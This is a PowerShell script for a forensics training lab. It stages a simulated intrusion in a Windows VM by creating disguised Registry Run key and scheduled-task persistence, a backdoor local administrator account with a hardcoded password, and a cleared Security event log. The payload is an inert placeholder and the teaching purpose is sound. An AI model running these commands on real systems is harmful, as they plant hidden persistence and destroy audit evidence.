<#
  PHASE 3 — Simulated incident
  =============================
  Run this INSIDE the Windows VM ONLY, as Administrator, AFTER Phase 2's
  snapshot is taken. Never run this on your real host machine.

  WHY A SIMULATION INSTEAD OF REAL MALWARE:
  We need realistic forensic artifacts to investigate, but using actual
  malware is unnecessary and risky even in a VM. Instead, we script the same
  *behaviors* real attackers use for persistence and defense evasion — the
  techniques themselves are real and mapped to MITRE ATT&CK, but nothing here
  is harmful: no payload, no destruction, no network callbacks.

  THE STORY (what you're investigating in Phase 5):
  An attacker got a foothold on this machine and:
    1. Set up persistence via a Registry Run key      (ATT&CK T1547.001)
    2. Set up a second, redundant persistence method
       via a Scheduled Task                            (ATT&CK T1053.005)
    3. Created a backdoor local admin account           (ATT&CK T1136.001)
    4. Tried to cover their tracks by clearing the
       Security event log                               (ATT&CK T1070.001)

  Each step below prints what it did and why, so you can cross-reference your
  findings in Phase 5 against this "answer key" afterward.
#>

$ErrorActionPreference = "Stop"
Write-Host "=== Simulated incident starting: $(Get-Date) ===" -ForegroundColor Yellow

# --- Step 1: Registry Run key persistence (T1547.001) ---
# A classic, extremely common persistence technique: anything listed under
# this key launches automatically every time the user logs in.
$runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$fakePayloadPath = "$env:APPDATA\Microsoft\Windows\svchost_update.ps1"
New-Item -ItemType Directory -Force -Path (Split-Path $fakePayloadPath) | Out-Null
Set-Content -Path $fakePayloadPath -Value "# benign placeholder - simulated persistence payload, does nothing"
Set-ItemProperty -Path $runKey -Name "WindowsUpdateHelper" -Value "powershell.exe -WindowStyle Hidden -File `"$fakePayloadPath`""
Write-Host "[1/4] Registry Run key persistence created: $runKey\WindowsUpdateHelper"

# --- Step 2: Scheduled Task persistence (T1053.005) ---
# A second persistence method, in case the first is found and removed.
$taskAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -File `"$fakePayloadPath`""
$taskTrigger = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "MicrosoftEdgeUpdateTaskMachine" -Action $taskAction -Trigger $taskTrigger -RunLevel Highest -Force | Out-Null
Write-Host "[2/4] Scheduled task persistence created: MicrosoftEdgeUpdateTaskMachine"

# --- Step 3: Backdoor local account (T1136.001) ---
# Gives the "attacker" a way back in even if the persistence above is cleaned up.
$securePass = ConvertTo-SecureString "TempP@ssw0rd!2024" -AsPlainText -Force
New-LocalUser -Name "svc_helpdesk" -Password $securePass -FullName "Helpdesk Service Account" -Description "Simulated backdoor account" -AccountNeverExpires | Out-Null
Add-LocalGroupMember -Group "Administrators" -Member "svc_helpdesk"
Write-Host "[3/4] Backdoor local admin account created: svc_helpdesk"

# --- Step 4: Clear the Security event log (T1070.001) ---
# Classic anti-forensics move. Ironically, clearing the log ITSELF generates
# Event ID 1102 ("The audit log was cleared") in the newly-emptied log, which
# is one of the most reliable indicators of tampering you can find. Sysmon's
# own log is untouched by this, since we only clear the Security log.
wevtutil cl Security
Write-Host "[4/4] Security event log cleared (this action itself is now logged as Event ID 1102)"

Write-Host ""
Write-Host "=== Simulated incident complete: $(Get-Date) ===" -ForegroundColor Yellow
Write-Host "Next step: move to Phase 4 and collect evidence WITHOUT further use of this VM."
